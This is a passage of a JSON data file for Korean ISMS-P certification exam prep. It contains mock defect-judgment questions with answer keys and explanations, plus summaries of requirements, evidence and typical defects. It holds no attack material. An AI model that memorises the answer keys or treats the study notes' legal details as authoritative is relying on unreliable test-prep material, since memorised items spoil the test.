      "explanation": "ISMS-P 2.6.4(원격접근 통제)에 따라 사외에서 사내망으로 원격 접속(VPN 등) 시에는 안전한 인증 수단(OTP, 보안토큰 등 다중인증 MFA)과 전송구간 암호화가 의무적으로 적용되어야 합니다."
    },
    {
      "id": "ismsp_r2_q9",
      "exam": 2,
      "exam_name": "2회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] 매일 전체 데이터베이스 백업을 수행하고 외장 하드디스크에 백업본을 저장하고 있으나, 최근 2년간 단 한 번도 실제 복구 모의훈련을 실시하지 않아 백업 데이터의 유효성을 검증하지 못한 경우 위반되는 인증기준은?",
      "choices": [
        "2.11.1 침해사고 예방",
        "2.9.3 백업 및 복구 관리",
        "2.10.3 악성코드 통제",
        "2.9.2 변경 관리",
        "1.3.2 운영 현황 관리"
      ],
      "answer": 2,
      "explanation": "ISMS-P 2.9.3(백업 및 복구 관리)에 따라 백업 매체의 정상 작동 여부와 데이터 복구 가능성을 검증하기 위해 연 1회 이상 정기적으로 실제 복구 훈련을 실시하고 그 결과를 기록해야 합니다."
    },
    {
      "id": "ismsp_r2_q10",
      "exam": 2,
      "exam_name": "2회 실전 결함판정 모의고사",
      "subject_id": 2,
      "subject_name": "2영역: 보호대책 요구사항 (64개)",
      "prompt": "[결함 판정] 100만 명의 개인정보 및 주민등록번호를 처리하는 개인정보처리시스템의 웹서버 및 DB 접속기록을 1년만 보관하고 이전 로그는 자동 삭제되도록 설정한 경우 위반되는 인증기준은?",
      "choices": [
        "2.7.2 암호화 적용",
        "2.9.1 운영 절차 관리",
        "2.5.1 사용자 계정 관리",
        "2.6.7 접속기록 관리",
        "3.4.1 개인정보 파기"
      ],
      "answer": 4,
      "explanation": "ISMS-P 2.6.7 및 개인정보 안전성 확보조치 기준에 따라 5만 명 이상의 고유식별정보 또는 민감정보를 처리하는 시스템의 접속기록은 최소 2년 이상 보관·관리해야 하므로 결함입니다."
    },
    {
      "id": "ismsp_r2_q11",
      "exam": 2,
      "exam_name": "2회 실전 결함판정 모의고사",
      "subject_id": 3,
      "subject_name": "3영역: 개인정보 처리단계별 요구 (22개)",
      "prompt": "[결함 판정] 온라인 회원가입 화면에서 '마케팅 활용 및 이벤트 안내(선택)' 항목에 동의하지 않았다는 이유로 다음 단계인 회원가입 완료 버튼이 비활성화되어 가입이 불가능한 경우 위반되는 인증기준은?",
      "choices": [
        "3.2.1 개인정보 현황 관리",
        "3.1.1 수집 동의 기준",
        "3.1.2 수집 제한",
        "3.5.1 정보주체 권리 보장",
        "3.3.1 개인정보 제공"
      ],
      "answer": 3,
      "explanation": "ISMS-P 3.1.2 및 개인정보 보호법 제16조에 따라 정보주체가 선택항목에 동의하지 않는다는 이유로 기본 서비스의 제공을 거부할 수 없으므로 명백한 법적 결함입니다."
    },
    {
      "id": "ismsp_r2_q12",
      "exam": 2,
      "exam_name": "2회 실전 결함판정 모의고사",
      "subject_id": 3,
      "subject_name": "3영역: 개인정보 처리단계별 요구 (22개)",
      "prompt": "[결함 판정] 고객 배송 업무를 외부 택배회사에 위탁하면서 위탁 계약서에 개인정보의 목적 외 이용 금지, 기술적·관리적 보호조치 등 법정 필수사항을 기재하였으나, 연 1회 실시해야 하는 수탁사 점검(관리·감독)을 2년간 전혀 수행하지 않은 경우 위반되는 인증기준은?",
      "choices": [
        "3.4.1 개인정보 파기",
        "3.3.2 업무 위탁에 따른 관리·감독",
        "3.1.4 민감정보 수집",
        "3.3.1 제3자 제공",
        "2.2.2 계약 시 보안요구"
      ],
      "answer": 2,
      "explanation": "ISMS-P 3.3.2(업무 위탁)에 따라 위탁자는 수탁사가 개인정보를 안전하게 처리하고 있는지 주기적으로(연 1회 이상) 관리·감독하고 실태 점검 결과를 문서화하여 보관해야 합니다."
    },
    {
      "id": "ismsp_r2_q13",
      "exam": 2,
      "exam_name": "2회 실전 결함판정 모의고사",
      "subject_id": 3,
      "subject_name": "3영역: 개인정보 처리단계별 요구 (22개)",
      "prompt": "[결함 판정] 회원이 자진 탈퇴를 요청하여 탈퇴 처리가 완료되었으나, 전자상거래법 등 타 법령에 따른 보존 근거가 없는 일반 정보(취미, 관심분야 등)가 탈퇴 후 6개월이 지나도록 운영 DB에 그대로 보관되고 있는 경우 위반되는 인증기준은?",
      "choices": [
        "3.2.1 현황 관리",
        "3.4.2 분리보관",
        "3.1.2 수집 제한",
        "3.4.1 개인정보의 파기",
        "3.5.1 정보주체 권리 보장"
      ],
      "answer": 4,
      "explanation": "ISMS-P 3.4.1(개인정보의 파기)에 따라 보유기간 경과나 탈퇴 등 처리 목적이 달성된 개인정보는 정당한 사유가 없는 한 지체 없이(5일 이내) 영구 파기해야 합니다."
    },
    {
      "id": "ismsp_r2_q14",
      "exam": 2,
      "exam_name": "2회 실전 결함판정 모의고사",
      "subject_id": 3,
      "subject_name": "3영역: 개인정보 처리단계별 요구 (22개)",
      "prompt": "[결함 판정] 외부 해킹 공격으로 인해 5만 명의 고객 개인정보가 유출된 사실을 2026년 11월 1일 09시에 인지하였으나, 내부 보고 및 원인 조사를 이유로 지체되어 11월 6일에야 관할 기관(KISA/보호위)에 신고한 경우 위반되는 인증기준은?",
      "choices": [
        "3.5.1 정보주체 권리 보장",
        "2.11.2 침해사고 대응",
        "3.5.2 개인정보 유출 통지 및 신고",
        "1.4.1 법적 요구사항 준수",
        "2.10.1 보안 모니터링"
      ],
      "answer": 3,
      "explanation": "ISMS-P 3.5.2 및 개정 개인정보 보호법에 따라 유출 사실을 안 때에는 정당한 사유가 없는 한 72시간 이내에 전문기관(보호위/KISA)에 신고해야 하므로 기한 초과 결함입니다."
    },
    {
      "id": "ismsp_r2_q15",
      "exam": 2,
      "exam_name": "2회 실전 결함판정 모의고사",
      "subject_id": 3,
      "subject_name": "3영역: 개인정보 처리단계별 요구 (22개)",
      "prompt": "[결함 판정] 전자상거래법에 따라 계약 및 청약철회 기록(5년 보존)을 위해 탈퇴 회원의 결제 내역을 보존하고 있으나, 이를 현재 활성 서비스 운영 데이터베이스의 동일 테이블에 탈퇴 플래그(is_deleted='Y')만 설정한 채 보관하고 있는 경우 위반되는 인증기준은?",
      "choices": [
        "3.4.1 개인정보의 파기",
        "2.7.2 암호화 적용",
        "3.4.2 개인정보의 분리보관",
        "2.6.2 개발망 분리",
        "3.2.2 개인정보 처리방침"
      ],
      "answer": 3,
      "explanation": "ISMS-P 3.4.2(개인정보의 분리보관)에 따라 타 법령에 의해 보존해야 하는 개인정보는 운영 중인 다른 개인정보와 물리적 또는 논리적으로 완전히 분리된 별도 저장소(DB)에 격리 보관하고 접근을 엄격히 통제해야 합니다."
    }
  ],
  "summaries": [
    {
      "title": "1영역. 관리체계 수립 및 운영 (16개 기준)",
      "topics": [
        {
          "name": "1.1.1 경영진의 참여 · 1.1.2 최고책임자의 지정",
          "points": [
            "<strong>요구사항(1.1.1):</strong> 최고경영진이 정보보호·개인정보보호 활동에 적극 참여하고, 정책 승인·자원 배정·주요 회의 주재 등 참여 활동의 증적이 남아야 한다.",
            "<strong>요구사항(1.1.2):</strong> 정보보호 및 개인정보보호를 총괄하는 최고책임자(CISO/CPO)를 공식 임명하고 권한·책임을 문서화한다. 망법상 CISO 겸직 제한 대상이면 준수 여부를 확인한다.",
            "<strong>증적:</strong> 경영진 회의록(정보보호 안건 상정), 정책·예산 승인 결재 문서, 임명장·직무기술서, 조직도.",
            "<strong>결함 판정 포인트:</strong> 최고책임자가 형식적으로만 지정되어 실제 의사결정 권한이 없거나, 회의록이 1회성으로만 존재하는 경우 결함.",
            "<strong>결함 사례:</strong> CISO를 실무 담당자로 지정했거나, 인증 범위의 보안 예산이 최고경영진 승인 없이 팀 단위로 편성된 경우."
          ]
        },
        {
          "name": "1.1.3 조직 구성 · 1.1.4 범위 설정",
          "points": [
            "<strong>요구사항(1.1.3):</strong> 정보보호 업무를 수행하는 조직·인력의 역할과 책임을 문서로 정하고, 부서 간 협조 체계를 구성한다. 실무 협의체·보안담당자 지정이 증적이다.",
            "<strong>요구사항(1.1.4):</strong> 인증 범위에 포함되는 서비스·시스템·네트워크·인프라·개발 환경과 개인정보 처리 흐름을 식별해 문서화한다. 물리적 위치와 클라우드 자원도 포함한다.",
            "<strong>증적:</strong> 조직도·직무기술서, 인증범위도(경계 정의), 자산목록, 개인정보 흐름도(수집-이용-제공-파기).",
            "<strong>결함 판정 포인트:</strong> 인증범위가 실제 운영 서비스와 불일치하거나, 위탁·클라우드로 이관된 시스템이 범위에서 누락된 경우 중대 결함.",
            "<strong>결함 사례:</strong> 관리대장에만 있는 서버는 범위에서 빠져 있고 실제로 서비스 중이거나, 개인정보 처리 흐름도에 DB·로그·백업이 표시되지 않은 경우."
          ]
        },
        {
          "name": "1.1.5 정책 수립 · 1.1.6 자원 할당",
          "points": [
            "<strong>요구사항(1.1.5):</strong> 정보보호·개인정보보호 정책과 세부 지침(접근통제·암호화·개발보안 등)을 수립하고 최고경영진 승인을 받아야 한다. 정책은 주기적(연 1회 이상)으로 검토·개정한다.",
            "<strong>요구사항(1.1.6):</strong> 정책 이행에 필요한 인력·예산·시설·도구 등 자원을 식별해 배정하고, 배정 내역과 집행 결과를 관리한다.",
            "<strong>증적:</strong> 정책·지침 문서(버전·승인 이력), 개정 이력, 예산 편성·집행 내역, 보안 솔루션 도입 계약.",
            "<strong>결함 판정 포인트:</strong> 정책이 승인 없이 배포되었거나 최근 1년간 검토 흔적이 없는 경우, 지침이 실제 운영(로그·설정)과 어긋나는 경우 결함.",
            "<strong>결함 사례:</strong> 정책에는 비밀번호 90일 변경이 명시되어 있으나 시스템 설정은 무기한이거나, 개정된 법령이 정책에 반영되지 않은 경우."
          ]
        },
        {
          "name": "1.2.1 위험 식별",
          "points": [
            "<strong>요구사항:</strong> 자산·위협·취약점을 식별해 위험 목록을 작성한다. 자산은 정보자산(데이터·SW·HW)과 개인정보 흐름을 포함하고, 위협은 외부·내부·환경 요인을 함께 고려한다.",
            "<strong>방법:</strong> 자산 기반 접근(자산-위협-취약점 매핑), 시나리오 기반 접근, 과거 사고·침해사고 통계 활용. 클라우드·위탁 자산도 식별 대상이다.",
            "<strong>증적:</strong> 자산목록·중요도 평가표, 위험 식별 결과표, 취약점 점검 결과, 위협 정보(ISAC·CVE) 수집 기록.",
            "<strong>결함 판정 포인트:</strong> 위험 식별이 최초 인증 시점에만 이루어지고 이후 변경(신규 서비스·시스템)이 반영되지 않은 경우 결함.",
            "<strong>결함 사례:</strong> 신규 오픈한 모바일 앱과 API 서버가 자산목록·위험 식별표에 없거나, 개인정보 처리 단계별 위험이 별도로 식별되지 않은 경우."
          ]
        },
        {
          "name": "1.2.2 위험 평가 · 1.2.3 위험 대책 수립",
          "points": [
            "<strong>요구사항(1.2.2):</strong> 위험의 발생 가능성과 영향도를 기준으로 위험 수준을 산정하고, 최고경영진이 승인한 수용 가능한 위험 수준(DoA)과 비교한다.",
            "<strong>요구사항(1.2.3):</strong> DoA를 초과하는 위험에 대해 감소·회피·전가·수용 중 처리 방법을 결정하고, 이행 계획(담당자·기한)·잔여 위험을 문서화한다.",
            "<strong>증적:</strong> 위험평가표(점수·등급), DoA 승인 문서, 위험 처리 계획·이행 결과, 잔여 위험 승인 기록.",
            "<strong>결함 판정 포인트:</strong> 위험 등급만 산정하고 대책·기한·담당자가 없거나, 고위험 항목이 이행되지 않은 채 방치된 경우 결함.",
            "<strong>결함 사례:</strong> 고위험으로 평가된 서버 3대의 패치 계획이 2년째 '예정'으로만 남아 있거나, 잔여 위험에 대한 경영진 승인이 없는 경우."
          ]
        },
        {
          "name": "1.3.1 대책 구현 및 운영",
          "points": [
            "<strong>요구사항:</strong> 수립한 위험 대책을 실제로 구현하고 운영해야 한다. 기술적 통제는 설정값으로, 관리적 통제는 절차·산출물로 증명한다.",
            "<strong>핵심 확인:</strong> 대책이 문서에만 존재하는지, 실제 시스템 설정·로그·산출물로 확인되는지가 심사의 핵심이다(문서-현장 일치성).",
            "<strong>증적:</strong> 대책 이행 결과보고, 시스템 설정 캡처, 점검 결과, 교육·훈련 기록, 계약서·협약서.",
            "<strong>결함 판정 포인트:</strong> 계획 대비 이행률이 낮거나, 이행되었더라도 증적이 없어 확인이 불가능한 경우 결함으로 판정된다.",
            "<strong>결함 사례:</strong> 접근통제 대책을 '적용 완료'로 보고했으나 실제 서버 설정에 반영되지 않았거나, 이행 증적이 개인 PC에만 있는 경우."
          ]
        },
        {
          "name": "1.3.2 내부 공유 · 1.3.3 교육 및 훈련",
          "points": [
            "<strong>요구사항(1.3.2):</strong> 정보보호 정책·지침·위험 관리 결과를 임직원과 이해관계자에게 공유하고, 최신본이 실제 업무에 활용되도록 관리한다.",
            "<strong>요구사항(1.3.3):</strong> 임직원 대상 정보보호 교육을 연 1회 이상 실시하고, 직무별(개발자·운영자·개인정보 취급자) 특화 교육과 신규 입사자 교육을 포함한다.",
            "<strong>증적:</strong> 공지·게시 이력, 사내 포털 게시물, 교육 계획·교재·출석부·수료율, 모의훈련 결과.",
            "<strong>결함 판정 포인트:</strong> 교육을 형식적으로 실시(출석부만 존재)했거나, 개인정보 취급자 교육이 누락된 경우 결함.",
            "<strong>결함 사례:</strong> 전 직원 교육은 있으나 개발자 대상 시큐어코딩 교육이 없거나, 교육 자료가 3년 전 버전인 경우."
          ]
        },
        {
          "name": "1.4.1 법적 요구사항 검토 · 1.4.2 점검 · 1.4.3 개선",
          "points": [
            "<strong>요구사항(1.4.1):</strong> 개인정보보호법·정보통신망법 등 관련 법령과 규제의 변경 사항을 등록·검토하고, 정책·통제에 반영한다(연 1회 이상).",
            "<strong>요구사항(1.4.2):</strong> 관리체계 운영 실태를 연 1회 이상 독립적·객관적으로 점검(내부감사)하고 결과를 최고경영진에게 보고한다.",
            "<strong>요구사항(1.4.3):</strong> 점검에서 발견된 결함을 시정하고, 원인을 분석해 재발방지 대책을 수립·이행한다.",
            "<strong>증적:</strong> 법령 검토 기록, 내부감사 계획·보고서·지적사항 목록, 시정 조치 결과, 경영진 보고 문서.",
            "<strong>결함 판정 포인트:</strong> 내부감사를 보안팀이 자기 업무에 대해 자체 점검하는 형태로 수행했거나, 지적사항이 시정되지 않은 채 방치된 경우 결함.",
            "<strong>결함 사례:</strong> 2023년 개인정보보호법 개정(국외이전·고지 의무) 이후에도 관련 절차가 갱신되지 않았거나, 전년도 지적사항이 3년 연속 미조치된 경우."
          ]
        }
      ]
    },
    {
      "title": "2영역. 보호대책 요구사항 (64개 기준)",
      "topics": [
        {
          "name": "2.1 정책·조직 관리 (2.1.1~2.1.2)",
          "points": [
            "<strong>요구사항(2.1.1):</strong> 정보보호 정책·지침을 최신 상태로 유지하고, 개정 시 이력(버전·승인·배포일)을 관리하며 폐기본의 사용을 막는다.",
            "<strong>요구사항(2.1.2):</strong> 정보보호 조직의 구성원·역할·책임을 정하고, 담당자 변경 시 인수인계와 권한 회수를 수행한다.",
            "<strong>증적:</strong> 정책 관리대장, 개정 이력, 조직·담당자 목록, 인수인계서.",
            "<strong>결함 판정 포인트:</strong> 최신 정책이 실제 업무 문서·시스템 설정에 반영되지 않은 경우(정책-현장 불일치) 결함.",
            "<strong>결함 사례:</strong> 퇴사한 담당자가 여전히 보안 담당자로 등재되어 있거나, 정책 개정 후 사내 포털에 구버전이 게시된 경우."
          ]
        },
        {
          "name": "2.2 인적 보안 (2.2.1~2.2.3)",
          "points": [
            "<strong>요구사항(2.2.1):</strong> 주요 직무자(권한 보유자·개인정보 취급자)를 지정하고 신원·자격을 확인한다. 채용 시 범죄·자격 조회는 법령 범위 내에서 수행한다.",
            "<strong>요구사항(2.2.2):</strong> 임직원·외부자에게 정보보호 서약을 받고, 퇴직 시 비밀유지 의무를 재확인한다.",
            "<strong>요구사항(2.2.3):</strong> 퇴직·직무변경 시 <strong>당일</strong> 계정·권한·출입카드·자산을 회수하고, 반납 결과를 기록한다.",
            "<strong>결함 판정 포인트:</strong> 퇴직자 계정이 잔존하거나, 직무 변경 후 이전 권한이 그대로 유지된 경우 중대 결함(실제 침해 사고의 단골 원인).",
            "<strong>결함 사례:</strong> 퇴사 3개월 후에도 VPN 계정이 활성 상태이거나, 부서 이동자의 이전 부서 문서 서버 접근 권한이 회수되지 않은 경우."
          ]
        },
        {
          "name": "2.3 외부자 보안 (2.3.1~2.3.3)",
          "points": [
            "<strong>요구사항(2.3.1):</strong> 협력업체·파견·유지보수 인력 등 외부자 현황을 관리하고, 업무 목적·기간·접근 범위를 명시한다.",
            "<strong>요구사항(2.3.2):</strong> 외부자와 계약 시 보안 요구사항(비밀유지·접근 제한·위반 시 조치)을 문서에 포함한다.",
            "<strong>요구사항(2.3.3):</strong> 외부자의 보안 요구사항 이행 여부를 주기적으로 확인하고, 위반 시 시정·계약 조치를 취한다.",
            "<strong>결함 판정 포인트:</strong> 외부자에게 상시 계정을 부여하면서 사용 기간·접근 범위 제한이 없거나, 계약서에 보안 조항이 없는 경우 결함.",
            "<strong>결함 사례:</strong> 유지보수 업체가 DB 전체 조회 권한을 상시 보유하거나, 외부자 출입기록·작업 이력 대장이 없는 경우."
          ]
        },
        {
          "name": "2.4 물리 보안 (2.4.1~2.4.4)",
          "points": [
            "<strong>요구사항(2.4.1·2.4.2):</strong> 전산실·통신실 등 보호구역을 지정하고, 출입자 인가·출입기록 보관·동행(에스코트) 규정을 운영한다. 출입기록은 최소 1년 이상 보관한다.",
            "<strong>요구사항(2.4.3):</strong> 보호구역 내 정보시스템(서버·네트워크 장비·저장매체)을 물리적으로 보호하고, 반출입 통제·잠금·CCTV를 적용한다.",
            "<strong>요구사항(2.4.4):</strong> 항온항습·소방·UPS 등 보호설비를 운영하고 점검 기록을 남긴다.",
            "<strong>결함 판정 포인트:</strong> 출입기록이 없거나 보관 기간 미달, 보호구역 내 무인·개방 상태, 폐기 매체의 물리적 파기 미확인 시 결함.",
            "<strong>결함 사례:</strong> 서버실 출입문이 상시 개방되어 있거나, 출입기록이 6개월만 보관되거나, 반출 승인 없는 노트북 반출이 확인된 경우."
          ]
        },
        {
          "name": "2.5 인증 및 권한 관리 (2.5.1~2.5.6)",
          "points": [
            "<strong>요구사항(2.5.1·2.5.3):</strong> 사용자 계정을 식별 가능하게 발급하고, 비밀번호·OTP·인증서 등 안전한 인증 수단을 적용한다. 서비스별 계정은 최소한으로 발급한다.",
            "<strong>요구사항(2.5.4):</strong> 비밀번호 규칙(3종 8자리 또는 2종 10자리), 초기 비밀번호 변경 강제, 주기적 변경·재사용 제한, 평문 저장 금지.",
            "<strong>요구사항(2.5.5):</strong> 관리자·특수 권한 계정(root·administrator·DB admin)을 별도 관리하고, 원격 접근 제한·작업 이력 기록을 적용한다.",
            "<strong>요구사항(2.5.6):</strong> 접근 권한을 정기적으로(연 1회 이상) 검토해 불필요 권한을 회수하고 검토 결과를 기록한다.",
            "<strong>결함 판정 포인트:</strong> 공용 계정 사용, 관리자 계정 공유, 권한 검토 결과 미기록, 퇴직자·장기 미사용 계정 잔존 시 결함.",
            "<strong>결함 사례:</strong> 운영팀 3명이 동일한 admin 계정을 공유하거나, 6개월 이상 로그인 없는 계정이 활성 상태로 남아 있는 경우."
          ]
        },
        {
          "name": "2.6 접근통제 (2.6.1~2.6.7)",
          "points": [
            "<strong>요구사항(2.6.1·2.6.2):</strong> 네트워크·정보시스템 접근을 업무 필요에 따라 최소 허용하고, 서버·DB·네트워크 장비의 접근 경로를 통제한다(화이트리스트·방화벽 정책).",
            "<strong>요구사항(2.6.6):</strong> 원격 접근은 승인된 인원·단말·경로로 제한하고, VPN·전용선·2차 인증을 적용하며 작업 이력을 남긴다.",
            "<strong>요구사항(2.6.7):</strong> 접속기록을 최소 1년(5만 명 이상 고유식별정보·민감정보 처리 시 2년) 보관하고, 접속기록과 다운로드 상황을 확인·점검할 주기·방법·사후조치절차를 내부 관리계획으로 정해 그에 따라 점검한다(고시 제2026-9호 제8조 제2항, 2026. 11. 1. 시행). 종전 '월 1회 이상' 숫자 기준은 삭제됐다.",
            "<strong>증적:</strong> 방화벽 정책표, 계정·권한 목록, 접속기록 원본, 내부 관리계획에 정한 주기·방법에 따른 점검 기록과 사후조치·결재.",
            "<strong>결함 판정 포인트:</strong> Any-Any 허용 정책, 접속기록 보관 기간 미달, 내부 관리계획에 점검 주기·방법·사후조치절차를 정하지 않은 경우, 점검 기록이 형식적(사본만 존재)인 경우 결함.",
            "<strong>결함 사례:</strong> DB 서버에 개발자 전체 IP 대역이 3306 포트로 허용되어 있거나, 접속기록 점검 결과가 '이상 없음' 한 줄로만 12개월치 존재하는 경우."
          ]
        },
        {
          "name": "2.7 암호화 적용 (2.7.1~2.7.2)",
          "points": [
            "<strong>요구사항(2.7.1):</strong> 개인정보·고유식별정보·비밀번호·바이오정보를 저장·전송 시 암호화하고, 암호 알고리즘·키 길이를 안전한 수준(AES-128 이상, SHA-256 이상)으로 정한다.",
            "<strong>요구사항(2.7.2):</strong> 암호키의 생성·이용·보관·배포·파기를 절차로 정하고, 키를 코드·설정파일에 하드코딩하지 않으며 접근을 최소화한다.",
            "<strong>핵심 기준:</strong> 비밀번호는 <strong>일방향 해시(bcrypt·PBKDF2 등 salt 포함)</strong>, 주민등록번호 등 고유식별정보는 저장 시 암호화, 전송 구간은 TLS 적용.",
            "<strong>결함 판정 포인트:</strong> 개인정보 컬럼이 평문이거나, 비밀번호를 SHA-256 단독·평문 저장, 전송 구간 HTTP 허용, 키 관리 절차·담당자 부재 시 결함.",
            "<strong>결함 사례:</strong> 회원 테이블의 휴대전화번호가 평문으로 저장되어 있거나, 소스코드에 DB 암호화 키가 커밋된 경우(즉시 중대 결함)."
          ]
        },
        {
          "name": "2.8 개발 보안 (2.8.1~2.8.6)",
          "points": [
            "<strong>요구사항(2.8.1·2.8.2):</strong> 개발 착수 시 보안 요구사항을 정의하고, 설계·구현 단계에서 보안 검토(위협 모델링·아키텍처 검토)를 수행한다.",
            "<strong>요구사항(2.8.3·2.8.5):</strong> 소스코드 보안약점 점검(정적 분석)을 수행하고, <strong>운영 데이터를 시험·개발 환경에서 사용하지 않는다</strong>(불가피하면 가명·마스킹 처리).",
            "<strong>요구사항(2.8.4·2.8.6):</strong> 개발·시험·운영 환경을 분리하고, 소스코드 및 배포 파일의 무단 변경·유출을 통제한다(형상관리·접근통제).",
            "<strong>결함 판정 포인트:</strong> 개발 서버에 운영 DB가 그대로 연결되어 있거나, 소스 저장소에 개인정보·키가 포함된 경우 중대 결함.",
            "<strong>결함 사례:</strong> 테스트 환경이 운영 개인정보 100만 건을 그대로 복제해 사용하거나, 형상관리 없이 개발자 PC에서 직접 운영 서버에 배포하는 경우."
          ]
        },
        {
          "name": "2.9 운영 보안 (2.9.1~2.9.4)",
          "points": [
            "<strong>요구사항(2.9.1·2.9.2):</strong> 변경 관리 절차(요청-검토-승인-이력)와 성능·용량 모니터링을 운영하고, 변경 시 영향 평가를 수행한다.",
            "<strong>요구사항(2.9.3):</strong> 중요 정보를 주기적으로 백업하고, 백업 데이터를 안전한 장소(분리·암호화)에 보관하며 <strong>연 1회 이상 복구 모의훈련</strong>을 실시한다.",
            "<strong>요구사항(2.9.4):</strong> 로그를 안전하게 보관(위변조 방지·최소 보관 기간)하고 정기적으로 검토한다.",
            "<strong>결함 판정 포인트:</strong> 변경 이력·승인 기록 부재, 백업은 있으나 복구 훈련 기록이 없는 경우, 로그가 시스템 계정으로 조작 가능한 경우 결함.",
            "<strong>결함 사례:</strong> 운영 서버 설정을 승인 없이 직접 변경했거나, 백업 파일이 운영 서버와 동일한 저장소에 있고 암호화되지 않은 경우."
          ]
        },
        {
          "name": "2.10~2.12 침해사고 예방·대응 및 재해복구",
          "points": [
            "<strong>요구사항(2.10.1·2.10.2):</strong> 패치·백신·취약점 점검 등 침해사고 예방 활동을 수행하고, 침해사고 대응 절차·조직·연락망을 수립한다.",
            "<strong>요구사항(2.11.1~2.11.3):</strong> 침해사고 탐지·대응·복구 절차를 운영하고, 사고 발생 시 원인 분석과 재발방지 대책을 수립하며 필요 시 외부기관(KISA)에 신고한다.",
            "<strong>요구사항(2.12.1):</strong> 재해·재난 대비 복구 계획(BCP/DRP)을 수립하고, RTO·RPO를 정해 주기적으로 모의훈련으로 검증한다.",
            "<strong>결함 판정 포인트:</strong> 대응 절차가 문서로만 존재하고 모의훈련·연락망 갱신이 없거나, RTO 목표 대비 실제 복구 시간이 검증되지 않은 경우 결함.",
            "<strong>결함 사례:</strong> 침해사고 대응 훈련이 3년간 없었거나, 재해복구센터는 계약만 있고 실제 전환 훈련 기록이 없는 경우."
          ]
        }
      ]
    },
    {
      "title": "3영역. 개인정보 처리단계별 요구사항 (22개 기준)",
      "topics": [
        {
          "name": "3.1.1 개인정보 수집·이용 동의",
          "points": [
            "<strong>요구사항:</strong> 수집·이용 시 목적, 항목, 보유기간, 동의 거부권 및 불이익을 명확히 고지하고 동의를 받는다. 필수·선택 항목을 구분한다.",
            "<strong>법적 근거:</strong> 개인정보보호법 제15조(수집·이용), 제22조(동의 방법 — 중요한 내용은 별도 구분·명확한 표시).",
            "<strong>증적:</strong> 동의 화면 캡처, 동의서 양식, 처리방침, 동의 이력 저장 데이터, 광고성 정보 수신 동의 분리 화면.",
            "<strong>결함 판정 포인트:</strong> 선택 항목 미동의 시 서비스 제공을 거부하거나, 동의 항목이 기본 체크되어 있거나, 동의 이력(일시·버전)을 저장하지 않은 경우 결함.",
            "<strong>결함 사례:</strong> '전체 동의'만 제공하고 개별 선택이 불가능하거나, 2022년 이후 개정 기준(만 14세 미만 법정대리인 동의 등)이 화면에 반영되지 않은 경우."
          ]
        },
        {
          "name": "3.1.2~3.1.4 수집 제한·주민번호·민감정보",
          "points": [
            "<strong>요구사항(3.1.2):</strong> 처리 목적에 필요한 최소 항목만 수집하고, 목적과 무관한 정보를 요구하지 않는다. 선택 항목 미동의를 이유로 한 불이익을 금지한다.",
            "<strong>요구사항(3.1.3):</strong> 주민등록번호는 법령에 구체적 근거가 있는 경우에만 처리하고, 근거 미비 시 처리하지 않는다. 수집 시 암호화·마스킹을 적용한다.",
            "<strong>요구사항(3.1.4):</strong> 사상·신념·건강·성생활 등 민감정보와 여권번호·운전면허번호 등 고유식별정보는 별도 동의 또는 법령 근거가 필요하다.",
            "<strong>결함 판정 포인트:</strong> 회원가입에 주민등록번호를 필수로 받거나, 목적과 무관한 직장·소득 정보를 수집하는 경우 결함.",
            "<strong>결함 사례:</strong> 법령 근거 없이 주민등록번호를 수집·보관하거나, 민감정보(병력)를 별도 동의 없이 상담 게시판 입력 항목으로 받는 경우."
          ]
        },
        {
          "name": "3.2.1~3.2.2 개인정보 이용 및 목적 외 이용 제한",
          "points": [
            "<strong>요구사항(3.2.1):</strong> 수집 목적 범위 내에서만 개인정보를 이용하고, 처리방침과 실제 이용 항목·목적을 일치시켜 관리한다.",
            "<strong>요구사항(3.2.2):</strong> 목적 외 이용·제공 시 별도 동의 또는 법령 근거가 필요하며, 가명정보 활용 시 적정성 검토·재식별 금지 조치를 갖춘다.",
            "<strong>증적:</strong> 처리방침, 개인정보 이용 현황표, 목적 외 이용 심의 기록, 가명처리 적정성 검토서.",
            "<strong>결함 판정 포인트:</strong> 마케팅 활용 동의 없이 수집 정보를 프로모션에 사용하거나, 처리방침에 없는 항목을 실제로 이용하는 경우 결함.",
            "<strong>결함 사례:</strong> 배송 목적으로 받은 연락처로 광고 문자를 발송하거나, 가명정보를 결합·분석하면서 적정성 검토 기록을 남기지 않은 경우."
          ]
        },
        {
          "name": "3.3.1 제3자 제공",
          "points": [
            "<strong>요구사항:</strong> 제3자 제공 시 정보주체의 별도 동의를 받고, 제공받는 자·목적·항목·보유기간을 고지·명시한다. 제공 내역을 관리대장으로 기록한다.",
            "<strong>법적 근거:</strong> 개인정보보호법 제17조(제3자 제공), 제18조(목적 외 이용·제공 제한).",
            "<strong>증적:</strong> 제공 동의 화면, 제공 계약서·협약서, 제공 대장(일시·항목·수신자), 수탁·제공 현황 공개(처리방침).",
            "<strong>결함 판정 포인트:</strong> 처리방침과 실제 제공처가 불일치하거나, 동의 없이 계열사·마케팅사에 제공한 경우 중대 결함.",
            "<strong>결함 사례:</strong> 제휴사 제공 동의를 받았으나 실제로는 5개사에 제공하면서 1개사만 공개했거나, 제공 대장이 존재하지 않는 경우."
          ]
        },
        {
          "name": "3.3.2 업무 위탁",
          "points": [
            "<strong>요구사항:</strong> 위탁 시 위탁 업무·범위를 계약서에 명시하고, 수탁자의 개인정보 보호 조치를 관리·감독한다(연 1회 이상 점검·교육).",
            "<strong>필수 기재:</strong> 위탁 목적, 처리 항목, 재위탁 제한, 안전성 확보조치, 손해배상·계약 해지 사유, 감독 권한.",
            "<strong>공개 의무:</strong> 위탁 현황(수탁자·업무 내용)을 처리방침에 공개한다.",
            "<strong>결함 판정 포인트:</strong> 재위탁이 계약 없이 이루어지거나, 수탁사 점검 기록이 없거나, 처리방침에 위탁 사실이 공개되지 않은 경우 결함.",
            "<strong>결함 사례:</strong> 콜센터 위탁업체가 재위탁한 상태를 위탁사가 인지하지 못하거나, 위탁 계약서에 안전성 확보조치 조항이 없는 경우."
          ]
        },
        {
          "name": "3.4.1~3.4.2 파기 및 분리보관",
          "points": [
            "<strong>요구사항(3.4.1):</strong> 보유기간 경과·목적 달성 시 <strong>지체 없이(5일 이내)</strong> 파기하고(법 제21조 제1항 본문), 파기 방법(파쇄·소각·완전 삭제)과 결과를 기록한다. 전자적 파일은 복구 불가능하게 삭제한다.",
